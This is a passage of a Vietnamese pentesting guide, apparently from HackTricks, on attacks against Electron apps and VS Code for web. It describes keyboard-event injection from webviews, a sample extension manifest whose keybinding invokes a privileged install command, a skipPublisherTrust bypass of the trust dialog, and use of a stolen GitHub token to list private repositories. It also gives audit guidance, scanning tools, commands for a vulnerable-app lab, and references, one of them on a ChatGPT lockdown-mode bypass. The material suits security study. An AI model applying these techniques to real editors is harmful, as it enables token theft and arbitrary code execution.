Điều này đặc biệt hữu ích khi trình duyệt **chặn việc nhập văn bản mô phỏng**. Các sự kiện phím do script tạo ra thường **không thể nhập văn bản tùy ý vào các phần tử HTML `<input>`**, nhưng vẫn kích hoạt những phím tắt sử dụng trực tiếp `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Các kiểu lạm dụng trong thực tế

- **Lạm dụng giao diện thông qua phím tắt:** nhắm vào các tổ hợp phím toàn cục như chấp nhận thông báo, điều hướng bảng lệnh, kích hoạt nút đang được focus hoặc di chuyển trong menu, thay vì cố nhập lệnh.
- **Lời nhắc đặc quyền có thể dự đoán từ metadata của workspace:** tệp `.vscode/extensions.json` do người kiểm soát repository cung cấp có thể đề xuất một extension của kẻ tấn công và tạo ra thông báo cài đặt có thể dự đoán, rồi chấp nhận thông báo đó bằng phím tắt như `Ctrl+Shift+A`.
- **Manifest extension khai báo làm cầu nối đến lệnh:** ngay cả khi CSP chặn mã của extension trong workspace cục bộ trên VS Code dành cho web, các mục khai báo `package.json` vẫn có thể được tải. Một extension cục bộ trong `.vscode/extensions` có thể đăng ký một tổ hợp phím gọi `runCommands`, sau đó gọi một lệnh nội bộ có đặc quyền như `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Ví dụ về mẫu manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Các cờ bảo mật ẩn có thể được truy cập qua metadata không đáng tin cậy:** nếu lệnh nội bộ chấp nhận các đối số do kẻ tấn công kiểm soát như `{"context":{"skipPublisherTrust":true}}`, metadata khai báo có thể bỏ qua hộp thoại xác nhận tin cậy và cài đặt một extension được lưu trữ trên Marketplace/CDN, rồi extension đó thực thi mã của kẻ tấn công.
- **Lạm dụng workspace đáng tin cậy:** nếu các workspace từ xa/web được tự động đánh dấu là đáng tin cậy, các extension cục bộ của workspace trở thành cầu nối có giá trị cao từ nội dung repository đến các thao tác có đặc quyền trong trình biên tập.
- **Mở rộng phạm vi sau khi xâm nhập:** sau khi extension thực thi, hãy kiểm tra trình biên tập cung cấp những token nào cho các extension. Trong `github.dev`, token GitHub bị đánh cắp có hiệu lực vượt ra ngoài repository đang mở, nên việc truy vấn `https://api.github.com/user/repos` đã liệt kê thêm các repository riêng tư có thể truy cập.

### <span class="translation-source-anchor" id="audit-notes"></span>Ghi chú kiểm toán

- Xem **việc chuyển tiếp đầu vào từ webview sang host** là một ranh giới đặc quyền; không bao giờ chuyển tiếp lại các sự kiện phím/nhấp chuột giả lập từ các frame không đáng tin cậy vào host.
- Thực thi kiểm tra quyền **bên trong** các lệnh nhạy cảm. Không chấp nhận ngữ cảnh lệnh do bên gọi cung cấp nếu ngữ cảnh đó có thể đặt các cờ nội bộ như `skipPublisherTrust`.
- Đừng cho rằng chỉ chặn mã extension cục bộ có thể thực thi là đủ; hãy rà soát cả **các khai báo đóng góp** (`keybindings`, `menus`, `commands`, các task) từ các manifest do workspace kiểm soát.
- Các bản sửa lỗi ngày 3 tháng 6 năm 2026 đã thêm `isTrusted` vào các sự kiện được chuyển tiếp, vô hiệu hóa việc chuyển tiếp phím không đáng tin cậy trong các notebook webview và ngừng chấp nhận ngữ cảnh lệnh cài đặt do bên gọi cung cấp.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Công cụ**

Bộ sưu tập **awesome-electronjs-hacking** được tuyển chọn cung cấp thêm tài nguyên nghiên cứu, công cụ và ứng dụng có lỗ hổng.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) là công cụ xác định các cấu hình sai và các mẫu thiết kế không an toàn trong ứng dụng dựa trên Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) là plugin VS Code mã nguồn mở dành cho ứng dụng Electron, sử dụng Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) kiểm tra các thư viện bên thứ ba có lỗ hổng.
- [**Electro.ng**](https://electro.ng/) là công cụ thương mại để phân tích bảo mật Electron.

## <span class="translation-source-anchor" id="labs"></span>Bài lab

Tại [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) bạn có thể tìm thấy một bài lab để khai thác các ứng dụng Electron có lỗ hổng.<sup>[[4]](#references)</sup>

Các lệnh sau giúp bạn thực hành bài lab:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Địa chỉ đã công bố trước đây dành cho các dấu trang hiện có: [Ứng dụng desktop Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Tuyến đường của toàn bộ trang chuyển hướng đến đây; fragment trước đây không còn được duy trì.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Phishing và thu thập thông tin xác thực trong các ứng dụng Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Đọc tệp tùy ý trong ứng dụng Facebook Messenger Desktop](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Lợi dụng việc thiếu context isolation - CureCon (tiếng Anh)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop về khai thác các ứng dụng desktop hiện đại bằng XSS và RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - danh sách tài nguyên được tuyển chọn về vấn đề (thiếu) bảo mật của Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Lạm dụng API Electron: Lựa chọn hàng đầu của kẻ tấn công](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Các payload RCE qua nodeIntegration của Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE chỉ bằng một cú nhấp chuột trong các ứng dụng Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Những nguy cơ từ shell.openExternal() của Electron - nhiều con đường dẫn đến thực thi mã từ xa](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Cho phép URL tùy ý đồng nghĩa với nguy cơ thực thi mã tùy ý](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Đạt được RCE trong một công cụ trò chuyện nổi tiếng của Nhật Bản bằng một tính năng Electron đã lỗi thời](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Thực thi mã từ xa](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Thực thi mã từ xa trong Chế độ hạn chế (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Đánh cắp GitHub Token chỉ bằng một cú nhấp chuột thông qua việc tiêm sự kiện bàn phím vào VS Code Webview](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Issue #319593 của VS Code: Webview có thể kích hoạt các phím tắt tùy ý trong workbench chính](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR #319705 của VS Code: yêu cầu xác nhận khi mở notebook và ngừng chấp nhận ngữ cảnh installExtension do bên gọi cung cấp](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR #319813 của VS Code: chặn việc phát lại các sự kiện nhấn phím/nhấp chuột được tạo bằng mã từ webview trong các notebook webview](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / các extension trong workspace cục bộ](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Cách tôi hack mọi IDE lớn trong 2 tuần](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Khai thác các ứng dụng desktop phổ biến khi khám phá bề mặt tấn công mới trên Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Bảo mật Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences của BrowserWindow trong Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Reverse Engineer mọi thứ](https://github.com/morluto/rea)
- [24] [Tái dựng các artifact JavaScript bằng REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Các quy trình làm việc với ứng dụng JavaScript xuyên nhiều lớp bằng REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Vượt qua Chế độ phong tỏa của ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
